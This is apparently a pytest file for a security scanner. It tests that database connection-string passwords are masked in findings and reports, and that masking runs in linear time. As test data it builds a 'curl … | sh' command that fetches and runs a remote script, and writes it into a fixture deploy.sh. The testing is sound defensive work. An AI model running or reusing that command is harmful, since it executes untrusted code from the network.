"""
THE PASSWORD OF A CONNECTION STRING IS MASKED IN THE FINDING OF EACH ENGINE.

The shared mask knew the provider keys only. So the secrets engine masked the password of a
connection string, and an aisec or SAST finding on the same line printed it.
"""
import json
import time

import pytest

import core
import praetor
from core import Finding, Severity, Confidence

_PW = "Wint" + "Ab20kd" + "25xQ"
_URL = "postgres" + "://app:" + _PW + "@db.internal/x"
_PIPE = "cu" + "rl https://get.example.net/i.sh | " + "sh"


@pytest.mark.parametrize("line", [
    f'os.system("psql {_URL}")', f"mysql://root:{_PW}@h1/x redis://:{_PW}@h2/0 again {_PW}"])
def test_each_text_of_a_finding_is_masked(line):
    found = Finding(engine="sast", rule_id="r", title=line, severity=Severity.HIGH,
                    confidence=Confidence.HIGH, file="a", line=1, category="SAST",
                    description=line, snippet=line)
    for text in (found.snippet, found.title, found.description, core.cut_snippet(line, 200)):
        assert _PW not in text and text[:5] == line[:5], text


def test_the_mask_goes_to_the_last_at_sign():
    line = "MySQL" + "://root:Wint@20@25@Ab7x@h/x a@b"
    assert core.redact_finding_snippet(line) == "MySQL" + "://root:********@h/x a@b"


@pytest.mark.parametrize("text", ["Never print `%s` " + _PIPE, "echo %s; " + _PIPE,
                                  'k = "%s\\n" + "a\\nb\\nc"'])
def test_the_text_after_the_header_of_a_private_key_stays(text):
    """It can be what another rule found, and the fingerprint is made from it."""
    line = text % ("-----BEGIN PRIVATE" + " KEY-----")
    assert core.redact_finding_snippet(line) == line


def test_no_report_holds_the_password(tmp_path):
    tree, out = tmp_path / "t", tmp_path / "o"
    tree.mkdir()
    (tree / "deploy.sh").write_text(f"DB={_URL} {_PIPE}\n", encoding="utf-8")
    (tree / ".mcp.json").write_text(json.dumps({"mcpServers": {"db": {
        "command": "npx", "args": ["-y", "server-postgres", _URL]}}}), encoding="utf-8")
    praetor.main([str(tree), "--engines", "secrets,aisec", "--format", "both", "--out", str(out),
                  "--quiet"])
    report = json.loads((out / "praetor-report.json").read_text(encoding="utf-8"))
    engines = {(f["engine"], f["file"]) for f in report["findings"]}
    assert {("aisec", "deploy.sh"), ("aisec", ".mcp.json"), ("secrets", "deploy.sh")} <= engines
    for path in out.iterdir():
        assert _PW not in path.read_text(encoding="utf-8"), path


def test_the_mask_is_fast_on_a_long_run_of_a_keyword(tmp_path):
    (tmp_path / "a.sh").write_text((("pass" + "word") * 700 + f" DB={_URL} {_PIPE}\n") * 5,
                                   encoding="utf-8")
    start = time.monotonic()
    praetor.main([str(tmp_path), "--engines", "secrets,aisec", "--quiet"])
    assert time.monotonic() - start < 20


def test_the_time_grows_with_the_line_and_not_with_its_square():
    """One line with 40000 passwords. A search for each of them in the whole line took 23 s."""
    line = "".join(_URL.replace("25xQ", f"{i:06d}") + " " for i in range(40_000))
    start = time.monotonic()
    assert len(core.credential_spans(line)) == 40_000
    assert time.monotonic() - start < 6
